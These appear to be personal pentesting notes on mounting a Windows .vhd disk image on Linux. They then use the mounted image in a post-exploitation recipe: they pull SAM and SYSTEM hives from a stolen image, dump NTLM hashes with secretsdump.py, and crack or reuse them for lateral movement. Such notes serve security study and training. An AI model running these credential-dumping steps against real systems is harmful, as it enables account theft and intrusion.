
```
9b9cfbc3-369e-11e9-a17c-806e6f6e6963.vhd
```

## QEMU Info
```
qemu-img info ./9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd 
```

## List Partitions
```
virt-filesystems --add ./9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd --partitions
```

get sda from this and mkdir mnt3
## Mount
```
guestmount --add ./9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd -m /dev/sda1 --ro /mnt3/
```

## When You Use `.vhd` Mounting on Linux (in a PrivEsc Context):

### 🔓 **1. Post-Exploitation of a Windows Target**

- You pop a box and download a `.vhd` (from Azure/Hyper-V/VMware).
    
- Mount on your **Linux attacker box** to dump:
    
    - `SAM` + `SYSTEM` → NTLM hashes
        
    - Offline creds, tokens, DPAPI blobs
        
- Then use that info to **pivot or escalate elsewhere**.
    

---

### 🎯 Example:

1. You get low-priv RDP access to a Windows host
    
2. You find a mounted `.vhd` or download it from Azure blob or local backup
    
3. On **your Kali**, mount the `.vhd`:
    
    bash
    
    CopyEdit
    
    `guestmount --add disk.vhd -m /dev/sda2 --ro /mnt/vhd`
    
4. Dump password hashes:
    
    bash
    
    CopyEdit
    
    `secretsdump.py -sam /mnt/vhd/Windows/System32/config/SAM -system /mnt/vhd/Windows/System32/config/SYSTEM LOCAL`
    
5. Crack or reuse hashes for **lateral movement or escalation**
